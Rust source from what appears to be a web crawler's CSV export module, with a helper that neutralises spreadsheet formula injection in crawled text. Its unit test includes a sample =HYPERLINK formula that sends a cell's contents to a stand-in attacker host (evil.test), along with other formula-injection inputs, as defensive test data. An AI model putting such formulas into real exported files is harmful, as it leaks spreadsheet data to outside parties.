//! CSV export of a tab and filter, as the table shows it.

use std::io::Write;
use std::path::Path;

use crawlcraft_core::tabs::matches;
use crawlcraft_core::{Analysis, FilterId, PageRecord, TabId, Thresholds};

use crate::issues::Issue;
use crate::overview::FilterCounts;
use crate::session::CrawlData;

/// A cell of a CSV line. Crawled text that a spreadsheet would run as a formula gets a `'` before it.
pub(crate) fn field(s: &str) -> String {
    let mark = if is_formula(s) { "'" } else { "" };
    if s.contains([',', '"', '\n', '\r']) { format!("\"{mark}{}\"", s.replace('"', "\"\"")) } else { format!("{mark}{s}") }
}

/// Whether a spreadsheet would take `s` for a formula. A number with a sign isn't one.
fn is_formula(s: &str) -> bool {
    s.starts_with(['=', '+', '-', '@', '\t', '\r']) && s.len() > 1 && s.parse::<f64>().is_err()
}

/// `tab`'s column headers, as the table shows them.
pub fn headers(tab: TabId, a: &Analysis) -> Vec<String> {
    tab.columns_in(a).iter().map(|c| c.header_in(a)).collect()
}

/// One record's cells under `tab`'s columns, as the table shows them.
pub fn cells(r: &PageRecord, tab: TabId, a: &Analysis) -> Vec<String> {
    tab.columns_in(a).iter().map(|c| c.value(r, a)).collect()
}

/// The records `tab`/`filter` shows, in crawl order.
pub fn shown<'a>(data: &'a CrawlData, a: &'a Analysis, th: &'a Thresholds, tab: TabId, filter: FilterId) -> impl Iterator<Item = &'a PageRecord> {
    data.records.iter().filter(move |r| matches(tab, filter, r, a, th))
}

/// Writes `tab`'s headers and then a row for each record to `path`; returns how many rows.
fn write_rows<'a>(tab: TabId, a: &Analysis, records: impl Iterator<Item = &'a PageRecord>, path: &Path) -> std::io::Result<usize> {
    let line = |cells: Vec<String>| cells.iter().map(|c| field(c)).collect::<Vec<_>>().join(",");
    let mut f = std::io::BufWriter::new(std::fs::File::create(path)?);
    writeln!(f, "{}", line(headers(tab, a)))?;
    let mut n = 0;
    for r in records {
        writeln!(f, "{}", line(cells(r, tab, a)))?;
        n += 1;
    }
    f.flush()?;
    Ok(n)
}

/// Writes the rows of `tab`/`filter` to `path` and returns how many were written.
pub fn csv(data: &CrawlData, a: &Analysis, th: &Thresholds, tab: TabId, filter: FilterId, path: &Path) -> std::io::Result<usize> {
    write_rows(tab, a, shown(data, a, th, tab, filter), path)
}

/// Writes the rows of the given URLs, in that order, with `tab`'s columns; returns how many were
/// written. A URL that isn't in the crawl is left out.
pub fn rows_csv(data: &CrawlData, a: &Analysis, tab: TabId, urls: &[String], path: &Path) -> std::io::Result<usize> {
    write_rows(tab, a, urls.iter().filter_map(|u| data.get(u)), path)
}

/// List mode: writes the uploaded URLs in upload order with the Internal tab's columns. A URL not
/// crawled (yet) gets its address and empty cells, so the file lines up with the list; one the
/// Respect switches left out of the results still gets its row.
pub fn list_csv(data: &CrawlData, a: &Analysis, path: &Path) -> std::io::Result<usize> {
    let cols = TabId::Internal.columns();
    let mut f = std::io::BufWriter::new(std::fs::File::create(path)?);
    writeln!(f, "{}", cols.iter().map(|c| field(c.header())).collect::<Vec<_>>().join(","))?;
    for url in &data.list_order {
        let line = match data.crawled(url) {
            Some(r) => cols.iter().map(|c| field(&c.value(r, a))).collect::<Vec<_>>(),
            None => {
                let mut cells = vec![String::new(); cols.len()];
                if let Some(c) = cells.first_mut() {
                    *c = field(url);
                }
                cells
            }
        };
        writeln!(f, "{}", line.join(","))?;
    }
    f.flush()?;
    Ok(data.list_order.len())
}

/// Writes the Issues list (name, kind, priority, URLs, % of total).
pub fn issues_csv(issues: &[Issue], path: &Path) -> std::io::Result<usize> {
    let mut f = std::io::BufWriter::new(std::fs::File::create(path)?);
    writeln!(f, "Issue Name,Issue Type,Issue Priority,URLs,% of Total")?;
    for i in issues {
        writeln!(f, "{},{},{},{},{:.2}", field(&i.name), i.kind.label(), i.priority.label(), i.urls, i.percent)?;
    }
    f.flush()?;
    Ok(issues.len())
}

/// One line of the crawl overview: a tab's filter, its label and how many URLs it shows.
pub struct OverviewLine {
    pub tab: TabId,
    pub filter: FilterId,
    pub label: String,
    pub urls: usize,
    /// Share of the tab's URLs, in percent.
    pub percent: f64,
}

/// Every supported tab's filters with their counts, as the Overview panel lists them.
pub fn overview(counts: &FilterCounts, a: &Analysis, th: &Thresholds) -> Vec<OverviewLine> {
    let mut out = Vec::new();
    for tab in TabId::ALL.into_iter().filter(|t| t.supported()) {
        let all = counts.get(tab, FilterId::All);
        for filter in tab.filters_in(a) {
            let urls = counts.get(tab, filter);
            let percent = if all == 0 { 0.0 } else { urls as f64 * 100.0 / all as f64 };
            out.push(OverviewLine { tab, filter, label: filter.label_in(tab, th, a), urls, percent });
        }
    }
    out
}

/// Writes every tab and filter with its URL count and share of the tab.
pub fn overview_csv(counts: &FilterCounts, a: &Analysis, th: &Thresholds, path: &Path) -> std::io::Result<usize> {
    let mut f = std::io::BufWriter::new(std::fs::File::create(path)?);
    writeln!(f, "Tab,Filter,URLs,% of Total")?;
    writeln!(f, "Summary,Total URLs Encountered,{},", counts.total)?;
    writeln!(f, "Summary,Total Internal URLs,{},", counts.internal)?;
    writeln!(f, "Summary,Total External URLs,{},", counts.external)?;
    writeln!(f, "Summary,Total Internal Indexable URLs,{},", counts.internal_indexable)?;
    writeln!(f, "Summary,Total Internal Non-Indexable URLs,{},", counts.internal_non_indexable)?;
    let lines = overview(counts, a, th);
    for l in &lines {
        writeln!(f, "{},{},{},{:.2}", field(l.tab.title()), field(&l.label), l.urls, l.percent)?;
    }
    f.flush()?;
    Ok(5 + lines.len())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_crawled_text_is_never_a_formula() {
        assert_eq!(field("=1+1"), "'=1+1");
        assert_eq!(field("=HYPERLINK(\"https://evil.test/?\"&A1,\"open\")"), "\"'=HYPERLINK(\"\"https://evil.test/?\"\"&A1,\"\"open\"\")\"");
        for s in ["@SUM(A1)", "+1+1", "-1+1", "\t=1", "\r=1"] {
            assert!(field(s).trim_start_matches('"').starts_with('\''), "{s:?}");
        }
        for s in ["-5", "+0.25", "-", "https://a.test/?a=1", "a=b", ""] {
            assert_eq!(field(s), s);
        }
    }
}
